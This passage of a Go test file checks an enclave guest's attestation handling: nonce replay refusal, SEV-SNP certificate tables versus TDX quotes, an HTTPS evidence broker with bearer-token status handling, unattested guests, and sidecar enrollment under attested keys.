	if _, err := guest.Evidence(context.Background(), nonce); !errors.Is(err, ErrEnclaveGuestNonce) {
		t.Errorf("a nonce answered twice: %v", err)
	}
	tsm.race = true
	var reportData [attestReportDataByteCount]byte
	if _, err := quoter.Quote(context.Background(), reportData); !errors.Is(err, ErrEnclaveGuestQuote) {
		t.Errorf("an entry another wrote too: %v", err)
	}
	if entries, _ := os.ReadDir(tsm.Path); len(entries) != 0 {
		t.Errorf("a refused entry left behind")
	}
}

// A quoter answering what a test sets: its provider, a synthetic quote over the report data, and a certificate table.
type testEnclaveGuestTableQuoter struct {
	stateLock        sync.Mutex
	provider         string
	certificateTable []byte
	// the evidence of every quote; nil for one that is no report, over its report data
	report []byte
}

func (self *testEnclaveGuestTableQuoter) Quote(ctx context.Context, reportData [attestReportDataByteCount]byte) (*EnclaveGuestQuote, error) {
	self.stateLock.Lock()
	defer self.stateLock.Unlock()
	evidence := bytes.Clone(self.report)
	if evidence == nil {
		evidence = append([]byte("synthetic-quote:"), reportData[:]...)
	}
	return &EnclaveGuestQuote{
		Provider:         self.provider,
		Evidence:         evidence,
		CertificateTable: bytes.Clone(self.certificateTable),
	}, nil
}

func (self *testEnclaveGuestTableQuoter) set(provider string, certificateTable []byte) {
	self.stateLock.Lock()
	defer self.stateLock.Unlock()
	self.provider, self.certificateTable = provider, certificateTable
}

// A guest booted on quoter as far as its long poll, which never answers, so its keys exist and nothing more; with B's
// bytes, and the func that ends the boot.
func testEnclaveGuestAtPoll(t *testing.T, quoter EnclaveGuestQuoter, settings *EnclaveGuestSettings) (*EnclaveGuest, []byte, func()) {
	t.Helper()
	bootstrapBytes, _ := testEnclaveGuestBootstrap(t)
	directory := testEnclaveLaunchDirectory(t, bootstrapBytes, nil)
	stall := &testEnclaveGuestStall{entered: make(chan struct{})}
	guest, err := NewEnclaveGuest(&EnclaveGuestArgs{
		Settings: settings,
		Launch:   &EnclaveLaunchDirectory{Path: directory, Settings: settings},
		Quoter:   quoter,
		Broker: func(*EnclaveGuestBrokerTarget, []byte) (EnclaveGuestBroker, error) {
			return stall, nil
		},
		Firewall:     NewEnclaveHostFirewall(&EnclaveHostFirewallArgs{System: &testEnclaveFirewallSystem{}}),
		TunInterface: "ur-ur",
		Enroll:       func(context.Context, *SidecarEnrollCredential) error { return nil },
	})
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() { done <- guest.Boot(ctx) }()
	select {
	case <-stall.entered:
	case err := <-done:
		cancel()
		t.Fatalf("the boot ended before its long poll: %v", err)
	}
	return guest, bootstrapBytes, func() {
		cancel()
		<-done
	}
}

// An incarnation answers for as long as it runs: past the nonces it remembers it forgets the oldest and refuses no new
// one, or the devices and SSH sessions of a few months would leave an enclave that nobody can verify or enter.
func TestEnclaveGuestAnswersPastTheNoncesItRemembers(t *testing.T) {
	settings := DefaultEnclaveGuestSettings()
	settings.NonceMaxCount = 3
	guest, _, end := testEnclaveGuestAtPoll(t, &testEnclaveGuestTableQuoter{provider: "tdx_guest"}, settings)
	defer end()
	nonce := func(number int) []byte {
		return bytes.Repeat([]byte{byte(number)}, settings.Formats.NonceByteCount)
	}
	for number := 1; number <= 4*settings.NonceMaxCount; number += 1 {
		if _, err := guest.Evidence(t.Context(), nonce(number)); err != nil {
			t.Fatalf("nonce %d: %v", number, err)
		}
		for last := max(1, number-settings.NonceMaxCount+1); last <= number; last += 1 {
			if _, err := guest.Evidence(t.Context(), nonce(last)); !errors.Is(err, ErrEnclaveGuestNonce) {
				t.Errorf("nonce %d was answered again after nonce %d: %v", last, number, err)
			}
		}
		if remembered := len(guest.nonces); settings.NonceMaxCount < remembered || remembered != len(guest.nonceOrder) {
			t.Fatalf("after nonce %d the guest remembers %d nonces, %d in order", number, remembered, len(guest.nonceOrder))
		}
	}
}

// The host's certificate table reaches the evidence answer with a SEV-SNP report alone, as the host gave it: configfs-tsm's
// auxblob read beside sev_guest's outblob, carried as certificate_table, and none with a TDX quote whatever came beside it;
// a table past the evidence bound answers nothing, and a device's format check holds the answer to the same bound
// (QD-1627, ctest-m14-01-enclave-vlek-table).
func TestEnclaveEvidenceCarriesCertificateTable(t *testing.T) {
	settings := DefaultEnclaveGuestSettings()
	table := append([]byte("synthetic certificate table:"), bytes.Repeat([]byte{0x7e}, 64)...)

	tsm := &testEnclaveConfigfs{EnclaveGuestConfigfsDirectory: EnclaveGuestConfigfsDirectory{Path: t.TempDir()}, provider: enclaveGuestProviderSnp, auxblob: table}
	var reportData [attestReportDataByteCount]byte
	quote, err := (&EnclaveGuestConfigfsQuoter{Configfs: tsm, Settings: settings}).Quote(context.Background(), reportData)
	if err != nil || quote.Provider != enclaveGuestProviderSnp || !bytes.Equal(quote.CertificateTable, table) {
		t.Fatalf("configfs-tsm's SEV-SNP quote: %v, %v", quote, err)
	}
	tsm.provider, tsm.auxblob = "", nil
	if quote, err := (&EnclaveGuestConfigfsQuoter{Configfs: tsm, Settings: settings}).Quote(context.Background(), reportData); err != nil || len(quote.CertificateTable) != 0 {
		t.Errorf("configfs-tsm's TDX quote: %v, %v", quote, err)
	}

	quoter := &testEnclaveGuestTableQuoter{}
	guest, bootstrapBytes, end := testEnclaveGuestAtPoll(t, quoter, settings)
	defer end()
	nonceCount := 0
	evidence := func() (*protocol.EnclaveEvidenceAnswer, error) {
		nonceCount += 1
		return guest.Evidence(context.Background(), bytes.Repeat([]byte{byte(nonceCount)}, settings.Formats.NonceByteCount))
	}

	quoter.set(enclaveGuestProviderSnp, table)
	answer, err := evidence()
	if err != nil || !bytes.Equal(answer.GetCertificateTable(), table) {
		t.Fatalf("a SEV-SNP answer's certificate table: %v, %v", answer, err)
	}
	result := &protocol.EnclaveEvidenceResult{Answer: answer, Bootstrap: bootstrapBytes}
	if _, err := CheckEnclaveEvidenceResult(result, settings.Formats); err != nil {
		t.Errorf("an answer with its table in bounds: %v", err)
	}
	answer.CertificateTable = make([]byte, settings.Formats.EvidenceMaxByteCount+1)
	if _, err := CheckEnclaveEvidenceResult(result, settings.Formats); !errors.Is(err, ErrEnclaveEvidenceInvalid) {
		t.Errorf("an answer with a table past the bound: %v", err)
	}

	quoter.set(enclaveGuestProviderSnp, nil)
	if answer, err := evidence(); err != nil || answer.CertificateTable != nil {
		t.Errorf("a SEV-SNP answer the host gave no table: %v, %v", answer, err)
	}
	quoter.set("tdx_guest", table)
	if answer, err := evidence(); err != nil || answer.CertificateTable != nil {
		t.Errorf("a TDX answer carried a table: %v, %v", answer, err)
	}
	quoter.set(enclaveGuestProviderSnp, make([]byte, settings.Formats.EvidenceMaxByteCount+1))
	if answer, err := evidence(); !errors.Is(err, ErrEnclaveGuestQuote) {
		t.Errorf("a table past the bound: %v, %v", answer, err)
	}
}

// The table rides with a report its chip's cloud key signed, which only the table proves, and not with one the chip's own
// key signed, though the host hands a table with either (QD-1526).
func TestEnclaveEvidenceCarriesATableForAVlekReportAlone(t *testing.T) {
	settings := DefaultEnclaveGuestSettings()
	quoter := &testEnclaveGuestTableQuoter{provider: enclaveGuestProviderSnp}
	guest, _, end := testEnclaveGuestAtPoll(t, quoter, settings)
	defer end()
	world := newTestSnpWorld(t)
	table := world.table()
	for index, c := range []struct {
		signer sevabi.ReportSigner
		want   []byte
	}{{signer: sevabi.VcekReportSigner}, {signer: sevabi.VlekReportSigner, want: table}} {
		world.report.SignerInfo = sevabi.ComposeSignerInfo(sevabi.SignerInfo{SigningKey: c.signer})
		quoter.report, quoter.certificateTable = world.raw(), table
		answer, err := guest.Evidence(context.Background(), bytes.Repeat([]byte{byte(index + 1)}, settings.Formats.NonceByteCount))
		if err != nil || !bytes.Equal(answer.GetEvidence(), quoter.report) || !bytes.Equal(answer.GetCertificateTable(), c.want) {
			t.Errorf("a report of signer %d: a table of %d bytes, want %d, %v", c.signer, len(answer.GetCertificateTable()), len(c.want), err)
		}
	}
}

// A broker whose long poll never answers, until its context ends: entered closes at its first post, after the keys
// exist.
type testEnclaveGuestStall struct {
	entered chan struct{}
	once    sync.Once
}

func (self *testEnclaveGuestStall) Exchange(ctx context.Context, post *protocol.EnclaveVmEvidencePost) (*protocol.EnclaveVmEvidencePoll, error) {
	self.once.Do(func() { close(self.entered) })
	<-ctx.Done()
	return nil, ctx.Err()
}

// The evidence route over HTTP: POST to B's broker under /v1/enclaves/<id>/evidence with the token as bearer and
// deterministic protobuf, 200 bringing the next, 204 an empty poll, and 401, 403, 404 and 410 the token refused for good.
func TestEnclaveGuestBrokerHttp(t *testing.T) {
	_, bootstrap := testEnclaveGuestBootstrap(t)
	settings := DefaultEnclaveGuestSettings()
	status := http.StatusOK
	var seen *http.Request
	var seenBody []byte
	server := httptest.NewTLSServer(http.HandlerFunc(func(writer http.ResponseWriter, request *http.Request) {
		seen = request
		seenBody, _ = io.ReadAll(request.Body)
		if status != http.StatusOK {
			writer.WriteHeader(status)
			return
		}
		answer, _ := proto.Marshal(&protocol.EnclaveVmEvidencePoll{Nonce: bytes.Repeat([]byte{0x21}, 32)})
		writer.Header().Set("Content-Type", computeServiceProtobufContentType)
		writer.Write(answer)
	}))
	defer server.Close()
	target := &EnclaveGuestBrokerTarget{BrokerUrl: server.URL, EnclaveId: bootstrap.GetEnclaveId()}
	broker, err := NewEnclaveGuestBrokerHttp(target, []byte("vm-token-synthetic"), server.Client(), settings)
	if err != nil {
		t.Fatal(err)
	}
	post := &protocol.EnclaveVmEvidencePost{Nonce: bytes.Repeat([]byte{0x20}, 32), Answer: []byte("an answer's bytes")}
	poll, err := broker.Exchange(context.Background(), post)
	if err != nil || !bytes.Equal(poll.GetNonce(), bytes.Repeat([]byte{0x21}, 32)) {
		t.Fatalf("the poll: %v, %v", poll, err)
	}
	if seen.Method != http.MethodPost || seen.URL.Path != "/v1/enclaves/"+hex.EncodeToString(bootstrap.GetEnclaveId())+"/evidence" ||
		seen.Header.Get("Authorization") != "Bearer vm-token-synthetic" || seen.Header.Get("Content-Type") != computeServiceProtobufContentType {
		t.Errorf("the request: %s %s %v", seen.Method, seen.URL.Path, seen.Header)
	}
	sent := &protocol.EnclaveVmEvidencePost{}
	if err := proto.Unmarshal(seenBody, sent); err != nil || !proto.Equal(sent, post) {
		t.Errorf("the body: %v", err)
	}
	status = http.StatusNoContent
	if poll, err := broker.Exchange(context.Background(), post); err != nil || len(poll.GetNonce()) != 0 || len(poll.GetSealedBundle()) != 0 {
		t.Errorf("an empty poll: %v, %v", poll, err)
	}
	for _, refused := range []int{http.StatusUnauthorized, http.StatusForbidden, http.StatusNotFound, http.StatusGone} {
		status = refused
		if _, err := broker.Exchange(context.Background(), post); !errors.Is(err, ErrEnclaveGuestBrokerRefused) {
			t.Errorf("status %d: %v", refused, err)
		}
	}
	status = http.StatusBadGateway
	if _, err := broker.Exchange(context.Background(), post); err == nil || errors.Is(err, ErrEnclaveGuestBrokerRefused) {
		t.Errorf("a passing failure: %v", err)
	}
	if _, err := NewEnclaveGuestBrokerHttp(&EnclaveGuestBrokerTarget{BrokerUrl: "http://compute.example", EnclaveId: bootstrap.GetEnclaveId()}, []byte("t"), server.Client(), settings); !errors.Is(err, ErrEnclaveBootRefused) {
		t.Errorf("a broker that is no https: %v", err)
	}
}

// A TEE's quoter whose quote holds nothing.
type testEnclaveGuestEmptyQuoter struct{}

func (testEnclaveGuestEmptyQuoter) Quote(context.Context, [attestReportDataByteCount]byte) (*EnclaveGuestQuote, error) {
	return &EnclaveGuestQuote{}, nil
}

// A room with no TEE of its own answers its keys and no evidence (CO-54), which the guest still binds to its B.
func TestEnclaveGuestUnattestedAnswersKeysAlone(t *testing.T) {
	quote, err := (EnclaveGuestUnattested{}).Quote(context.Background(), [attestReportDataByteCount]byte{})
	if err != nil || len(quote.Evidence) != 0 || len(quote.CertificateTable) != 0 {
		t.Errorf("an unattested quote: %v, %v", quote, err)
	}
	settings := DefaultEnclaveGuestSettings()
	nonce := func(fill byte) []byte { return bytes.Repeat([]byte{fill}, settings.Formats.NonceByteCount) }
	guest, _, end := testEnclaveGuestAtPoll(t, EnclaveGuestUnattested{}, settings)
	defer end()
	if answer, err := guest.Evidence(context.Background(), nonce(1)); err != nil || len(answer.GetEvidence()) != 0 || enclavePublicKeysCheck(answer.GetKeys()) != nil {
		t.Errorf("a room's keys: %v, %v", answer, err)
	}
	// a session asks for evidence, which a room has none of
	if answer, err := guest.quoteEvidence(context.Background(), nonce(2), []byte("a session's exchange hash")); answer != nil || err == nil {
		t.Errorf("a room answered a session: %v, %v", answer, err)
	}
	// a guest with a TEE whose quote comes empty answers nothing
	attested, _, endAttested := testEnclaveGuestAtPoll(t, testEnclaveGuestEmptyQuoter{}, settings)
	defer endAttested()
	if answer, err := attested.Evidence(context.Background(), nonce(1)); answer != nil || !errors.Is(err, ErrEnclaveGuestQuote) {
		t.Errorf("an empty quote: %v, %v", answer, err)
	}
	if enclaveGuestBuildQuoter == nil {
		if _, err := EnclaveGuestBuildQuoter(DefaultEnclaveGuestSettings()); !errors.Is(err, ErrEnclaveGuestQuote) {
			t.Errorf("a build with no TEE gave a quoter: %v", err)
		}
	}
}

// A TEE that answers with nothing.
type testEnclaveGuestSilentQuoter struct{}

// An empty quote: hardware that vouches for nothing.
func (testEnclaveGuestSilentQuoter) Quote(ctx context.Context, reportData [attestReportDataByteCount]byte) (*EnclaveGuestQuote, error) {
	return &EnclaveGuestQuote{}, nil
}

// A room's guest answers its device's nonce with its five keys and no evidence, which the Cathedral path alone takes;
// a guest whose TEE gives nothing answers no nonce, and neither binds an SSH session.
func TestEnclaveGuestRoomAnswersItsNonce(t *testing.T) {
	for _, row := range []struct {
		quoter EnclaveGuestQuoter
		room   bool
	}{
		{quoter: EnclaveGuestUnattested{}, room: true},
		{quoter: &EnclaveGuestUnattested{}, room: true},
		{quoter: testEnclaveGuestSilentQuoter{}},
	} {
		func() {
			settings := DefaultEnclaveGuestSettings()
			guest, _, end := testEnclaveGuestAtPoll(t, row.quoter, settings)
			defer end()
			answer, err := guest.Evidence(context.Background(), bytes.Repeat([]byte{1}, settings.Formats.NonceByteCount))
			if !row.room {
				if !errors.Is(err, ErrEnclaveGuestQuote) {
					t.Errorf("a TEE that gave nothing: %v, %v", answer, err)
				}
			} else if err != nil || !enclaveRoomAnswer(answer, false) {
				t.Errorf("a room's answer from %T: %v, %v", row.quoter, answer, err)
			}
			answer, err = guest.quoteEvidence(context.Background(), bytes.Repeat([]byte{2}, settings.Formats.NonceByteCount), []byte("exchange"))
			if err == nil {
				t.Errorf("%T bound an SSH session with %v", row.quoter, answer)
			}
		}()
	}
}

// An enclave enrolls under the keys its evidence bound (§11.7 step 8; IC-3): the identity, ClientKey and ReaderKey it
// made at boot and the sidecar id the device drew, the binding naming that client under the attested ClientKey, and no
// key made anew; on a keychain in memory alone, a first enrollment alone, with keys in their forms, each refusal before
// anything is sent.
func TestEnrollWithAttestedKeys(t *testing.T) {
	keys, err := newEnclaveGuestKeys()
	if err != nil {
		t.Fatal(err)
	}
	attested := func() *SidecarAttestedKeys {
		return &SidecarAttestedKeys{
			SidecarId:     testEnclaveAttestedSidecarId,
			IdentitySeed:  bytes.Clone(keys.identitySeed),
			ClientKeySeed: bytes.Clone(keys.clientKeySeed),
			ReaderKeySeed: bytes.Clone(keys.readerKeySeed),
		}
	}
	world := newTestEnrollWorld(t)
	credential := &SidecarEnrollCredential{AuthKey: testAuthKeyBearer(), AttestedKeys: attested()}
	if err := world.sidecar.Enroll(context.Background(), credential); err != nil {
		t.Fatal(err)
	}
	if credential.AttestedKeys.IdentitySeed[0] != 0 || !bytes.Equal(credential.AttestedKeys.IdentitySeed, make([]byte, 32)) {
		t.Error("the credential's attested seeds were not erased")
	}
	awaitSidecarStatus(t, world.sidecar, atStatus(SidecarStateOffline, 1))
	identity := world.sidecar.currentIdentity()
	identityKeySha256 := bridge.SigningKeyHash(identity.IdentityPublicKey)
	if identity.SidecarId != testEnclaveAttestedSidecarId || !bytes.Equal(identityKeySha256[:], keys.public.GetIdentityPublicKey()) ||
		!bytes.Equal(identity.ClientPublicKey, keys.public.GetClientPublicKey()) {
		t.Fatalf("the identity is not the attested one: %+v", identity)
	}
	// the binding api recorded names the client under the attested ClientKey, signed by the attested identity key; read
	// under the fake's lock, since the new generation's push client is sending meanwhile
	world.api.stateLock.Lock()
	signedBinding := bytes.Clone(world.api.bindingsBy[testEnclaveAttestedSidecarId])
	enrollPath, enrollBodyBytes := world.api.paths[0], bytes.Clone(world.api.bodies[0])
	world.api.stateLock.Unlock()
	binding, err := VerifySidecarIdentityBinding(signedBinding)
	if err != nil || binding.SidecarId != testEnclaveAttestedSidecarId || binding.ClientId != identity.ClientId {
		t.Fatalf("the binding: %+v, %v", binding, err)
	}
	enrollBody := map[string]any{}
	if err := json.Unmarshal(enrollBodyBytes, &enrollBody); enrollPath != "/network/enroll" || err != nil {
		t.Fatalf("the first request: %s, %v", enrollPath, err)
	}
	if enrollBody["client_public_key"] != base64.StdEncoding.EncodeToString(keys.public.GetClientPublicKey()) &&
		enrollBody["client_public_key"] != hex.EncodeToString(keys.public.GetClientPublicKey()) {
		t.Errorf("the enrollment's client key is not the attested one: %v", enrollBody["client_public_key"])
	}
	secrets := world.instance.secrets(world.api.networkId, sidecarCoreSecretsNamespace)
	readerKey, err := secrets.Get(sidecarReaderKeyRecordName)
	if err != nil || !bytes.Equal(readerKey, keys.readerKeySeed) {
		t.Errorf("the first ReaderKey is not the attested one: %v", err)
	}

	// a second enrollment of the same sidecar refuses before anything is sent. The first's generation runs meanwhile, and
	// its push client asks for a resync on its own (§6.8), so its /sidecar/sync/ requests come when they come and are not
	// enrollment's (TestEnrollAttestedRefusalReachesNoSend holds the refusal before the send on the hooks leg)
	enrollmentPaths := func() []string {
		return slices.DeleteFunc(world.api.requestedPaths(), func(path string) bool {
			return strings.HasPrefix(path, "/sidecar/sync/")
		})
	}
	sent := len(enrollmentPaths())
	if err := world.sidecar.Enroll(context.Background(), &SidecarEnrollCredential{AuthKey: testAuthKeyBearer(), AttestedKeys: attested()}); !errors.Is(err, ErrSidecarEnrollAttested) {
		t.Errorf("a second attested enrollment: %v", err)
	}
	if paths := enrollmentPaths(); len(paths) != sent {
		t.Errorf("a refused attested enrollment sent %v", paths[sent:])
	}

	// keys on a keychain that reaches a disk, a --replace, and seeds out of their forms refuse before anything is sent
	backend, err := NewSidecarOsBackend(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	onDisk := newTestEnrollWorldOn(t, backend)
	if err := onDisk.sidecar.Enroll(context.Background(), &SidecarEnrollCredential{AuthKey: testAuthKeyBearer(), AttestedKeys: attested()}); !errors.Is(err, ErrSidecarEnrollAttested) {
		t.Errorf("attested keys on a disk's keychain: %v", err)
	}
	if paths := onDisk.api.requestedPaths(); len(paths) != 0 {
		t.Errorf("sent %v", paths)
	}
	for name, change := range map[string]func(credential *SidecarEnrollCredential){
		"replace":   func(credential *SidecarEnrollCredential) { credential.Replace = true },
		"ephemeral": func(credential *SidecarEnrollCredential) { credential.Ephemeral = true },
		"short identity": func(credential *SidecarEnrollCredential) {
			credential.AttestedKeys.IdentitySeed = credential.AttestedKeys.IdentitySeed[:16]
		},
		"no client key":     func(credential *SidecarEnrollCredential) { credential.AttestedKeys.ClientKeySeed = nil },
		"a bad reader seed": func(credential *SidecarEnrollCredential) { credential.AttestedKeys.ReaderKeySeed = []byte("short") },
		"no sidecar id":     func(credential *SidecarEnrollCredential) { credential.AttestedKeys.SidecarId = Id{} },
	} {
		fresh := newTestEnrollWorld(t)
		credential := &SidecarEnrollCredential{AuthKey: testAuthKeyBearer(), AttestedKeys: attested()}
		change(credential)
		if err := fresh.sidecar.Enroll(context.Background(), credential); !errors.Is(err, ErrSidecarEnrollAttested) {
			t.Errorf("%s: %v", name, err)
		}
		if paths := fresh.api.requestedPaths(); len(paths) != 0 {
			t.Errorf("%s: sent %v", name, paths)
		}
	}
	if (&SidecarEnrollCredential{AttestedKeys: attested()}).String() != "SidecarEnrollCredential{auth key, attested keys}" {
		t.Error("the credential prints more than its kind")
	}
}

// The sidecar id a test's attested enrollment names, as a device would draw it.
var testEnclaveAttestedSidecarId = NewId()
